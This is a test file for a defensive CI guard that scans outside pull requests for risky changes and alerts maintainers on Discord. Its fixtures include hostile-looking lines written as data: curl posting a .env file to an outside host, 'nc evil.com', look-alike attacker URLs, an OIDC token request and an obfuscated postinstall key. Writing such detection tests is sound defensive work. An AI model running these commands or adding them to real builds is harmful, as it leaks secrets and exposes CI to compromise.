import assert from "node:assert/strict";
import { mkdtemp, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { test } from "node:test";
import { findings, message, run } from "./guard-outside-pull-requests.mjs";

const file = (filename, lines = [], extra = {}) => ({
    filename,
    status: "modified",
    sha: "abc",
    additions: lines.length,
    changes: lines.length,
    patch: ["@@ -0,0 +1 @@", ...lines.map((line) => `+${line}`)].join("\n"),
    ...extra,
});
const reasons = (...files) => findings(files).map((f) => f.reason);
const RIGHTS = "runs with rights in CI";
const TOKENS = "asks for tokens or secrets";
const UNREAD = "change too large to read";

// The shape of #24502.
const probe = file(".github/workflows/probe.yml", [
    "on: pull_request",
    "permissions:",
    "  id-token: write",
    '  - run: curl -H "Bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" "$ACTIONS_ID_TOKEN_REQUEST_URL"',
]);

test("reports workflows that ask for tokens or secrets", () => {
    assert.deepEqual(reasons(probe), [RIGHTS, TOKENS]);
    // The shape of #24036 and #24037.
    const inherit = file(".github/workflows/ci-unified.yml", [
        "    uses: someone/.github/.github/workflows/ci.yml@v1",
        "    secrets: inherit",
    ]);
    assert.deepEqual(reasons(inherit), [RIGHTS, TOKENS]);
});

test("reports files that privileged workflows run, also when moved away", () => {
    for (const path of [
        "apps/agents/weaver/run.sh",
        "operations/news/scripts/deliver.py",
        "operations/app-management/app.js",
        "packages/sdk/.npmrc",
        "gen.pollinations.ai/scripts/push-generation-secrets.mjs",
        "operations/infrastructure/gpu/zonos/deploy.sh",
    ])
        assert.deepEqual(reasons(file(path, ["x"])), [RIGHTS], path);
    const moved = file("docs/old.yml", [], {
        status: "renamed",
        previous_filename: ".github/workflows/guard-outside-pull-requests.yml",
        patch: undefined,
    });
    assert.deepEqual(reasons(moved), [RIGHTS]);
});

test("reports install scripts and outside hosts in build files", () => {
    const install = (line) => reasons(file("apps/x/package.json", [line]));
    assert.deepEqual(install('"postinstall": "node setup.js"'), [
        "adds an install script",
    ]);
    assert.deepEqual(install('"post\\u0069nstall": "node setup.js"'), [
        "adds an install script",
    ]);
    assert.deepEqual(install('"prepublishOnly": "node setup.js"'), [
        "adds an install script",
    ]);
    const release = (path, lines = ['"deploy:production": "node ./x.mjs"']) =>
        reasons(file(path, lines));
    assert.deepEqual(release("gen.pollinations.ai/package.json"), [
        "changes a release command",
    ]);
    const split = ['"deploy:production"', ': "node ./x.mjs"'];
    assert.deepEqual(release("gen.pollinations.ai/package.json", split), [
        "changes a release command",
    ]);
    assert.deepEqual(release("apps/x/package.json"), []);
    const build = (line) => reasons(file("apps/x/build.sh", [line]));
    const outside = ["contacts an outside host"];
    assert.deepEqual(build("curl -d @.env https://ntfy.sh/x"), outside);
    assert.deepEqual(build('curl -d @.env "$HOST"'), outside);
    assert.deepEqual(
        build('curl -H "Origin: https://pollinations.ai" "$HOST"'),
        outside,
    );
    assert.deepEqual(build("nc evil.com 44 # http://localhost/"), outside);
    assert.deepEqual(build("curl https://pollinations.ai.evil.com/"), outside);
    assert.deepEqual(build("curl https://pollinations.ai@evil.com/"), outside);
    assert.deepEqual(build("curl https://gen.pollinations.ai/models"), []);
    assert.deepEqual(build("curl http://localhost:3000/"), []);
});

test("reports what it can't read in full", () => {
    const unread = { patch: undefined, additions: 9, changes: 9 };
    assert.deepEqual(reasons(file("src/a.ts", [], unread)), [UNREAD]);
    const cut = file("src/a.ts", ["one"], { additions: 2 });
    assert.deepEqual(reasons(cut), [UNREAD]);
    const binary = { patch: undefined };
    assert.deepEqual(reasons(file("src/a.ts", [], binary)), [UNREAD]);
    const lost = file("src/a.ts", ["one"], { changes: 2 });
    assert.deepEqual(reasons(lost), [UNREAD]);
    assert.deepEqual(reasons(file("a.png", [], unread)), [UNREAD]);
    const many = Array.from({ length: 300 }, (_, i) => file(`src/${i}.ts`));
    assert.deepEqual(reasons(...many), [UNREAD]);
});

test("stays silent on normal contributions", () => {
    assert.deepEqual(
        reasons(
            file("operations/app-management/app.json", ['"name": "My app"']),
            file("shared/registry/text.ts", ['url: "https://example.com"']),
            file("apps/x/package.json", ['"build": "vite build"']),
            file("apps/x/wrangler.jsonc", ['"name": "x"']),
            file("image.png", [], { patch: undefined }),
            file("src/gone.ts", [], { patch: undefined, status: "removed" }),
        ),
        [],
    );
});

test("the message can't mention anyone or break its layout", () => {
    const pull = { number: 7, user: { login: "someone" } };
    const text = message("o/r", pull, [
        { path: "a`\n@everyone <@1> [x](y)", reason: RIGHTS },
    ]);
    assert.equal(text.split("\n").length, 3);
    assert.match(text, /- `a\?\?@everyone \?@1\? \?x\?\?y\?`: runs with/);
});

// Runs the script against recorded answers and returns the Discord messages.
async function check(t, { compare, runs = [], pull = {}, discord = 200 }) {
    const event = join(await mkdtemp(join(tmpdir(), "guard-")), "event.json");
    const pull_request = {
        number: 7,
        user: { login: "someone", id: 1, type: "User" },
        head: { sha: "new", ref: "a/b", repo: { full_name: "f/r" } },
        base: { sha: "base" },
        ...pull,
    };
    await writeFile(event, JSON.stringify({ pull_request }));
    const sent = [];
    t.mock.method(globalThis, "fetch", async (url, init) => {
        if (String(url) === "https://discord.test/hook?wait=true") {
            sent.push(JSON.parse(init.body));
            return new Response(null, { status: discord });
        }
        const sha = String(url).split("/compare/base...")[1];
        if (!sha) {
            assert.match(
                String(url),
                /\/guard-outside-pull-requests\.yml\/runs\?event=pull_request_target&status=success&.*branch=a%2Fb$/,
            );
            return Response.json({ workflow_runs: runs });
        }
        if (compare[sha] === "down") return new Response("{}", { status: 500 });
        return compare[sha]
            ? Response.json({ files: compare[sha] })
            : new Response("{}", { status: 404 });
    });
    const done = run({
        GITHUB_TOKEN: "t",
        GITHUB_REPOSITORY: "o/r",
        GITHUB_RUN_ID: "2",
        GITHUB_EVENT_PATH: event,
        DISCORD_WEBHOOK_URL: "https://discord.test/hook",
    });
    return {
        sent,
        error: await done.then(
            () => null,
            (e) => e,
        ),
    };
}
const earlier = [
    { id: 1, display_title: "PR 7", head_sha: "old" },
    { id: 0, display_title: "PR 7", head_sha: "older" },
];

const alerted = ({ sent, error }) => {
    assert.equal(error, null);
    assert.equal(sent.length, 1);
    assert.match(sent[0].content, /^\*\*Check this outside pull request/);
};

test("alerts once, and again only when the matching content changes", async (t) => {
    const first = await check(t, { compare: { new: [probe] } });
    alerted(first);
    assert.deepEqual(first.sent[0].allowed_mentions, { parse: [] });

    const other = file("src/a.ts", ["x"]);
    const same = { new: [probe, other], old: [probe] };
    const again = await check(t, { compare: same, runs: earlier });
    assert.equal(again.error, null);
    assert.deepEqual(again.sent, []);

    const changed = file(probe.filename, ["  id-token: write", "x"]);
    const compare = { new: [changed], old: [probe] };
    alerted(await check(t, { compare, runs: earlier }));

    // Only the command on the line after the script's name changes.
    const script = (command) =>
        file("apps/x/package.json", ['"postinstall":', command]);
    const next = { new: [script('"node x.js"')], old: [script('"echo"')] };
    alerted(await check(t, { compare: next, runs: earlier }));

    // The earlier commit is gone after a force push.
    const gone = await check(t, { compare: { new: [probe] }, runs: earlier });
    alerted(gone);

    // More files than the API lists: every push alerts.
    const many = Array.from({ length: 300 }, (_, i) => file(`src/${i}.ts`));
    const big = await check(t, {
        compare: { new: many, old: many },
        runs: earlier,
    });
    alerted(big);

    // Another pull request from a branch with the same name.
    const others = [{ ...earlier[0], display_title: "PR 8" }];
    const pr8 = await check(t, { compare: same, runs: others });
    alerted(pr8);
});

test("skips the team and this repository's bots, not a fork's bot", async (t) => {
    const compare = { new: [probe] };
    const count = async (pull) => {
        const { sent, error } = await check(t, { compare, pull });
        assert.equal(error, null);
        return sent.length;
    };
    const bot = { login: "b[bot]", id: 3, type: "Bot" };
    const head = { sha: "new", ref: "x", repo: { full_name: "o/r" } };
    assert.equal(await count({ user: { id: 5099901, type: "User" } }), 0);
    assert.equal(await count({ user: bot, head }), 0);
    assert.equal(await count({ user: bot }), 1);
});

test("a failed read or delivery fails the run", async (t) => {
    const unread = await check(t, { compare: {} });
    assert.match(unread.sent[0].content, /Couldn't check/);
    assert.ok(unread.error);
    const half = { new: [probe], old: "down" };
    const unknown = await check(t, { compare: half, runs: earlier });
    assert.match(unknown.sent[0].content, /Couldn't check/);
    assert.ok(unknown.error);
    const refused = await check(t, { compare: { new: [probe] }, discord: 500 });
    assert.match(refused.error.message, /Discord: 500/);
    assert.equal(refused.sent.length, 1);
});
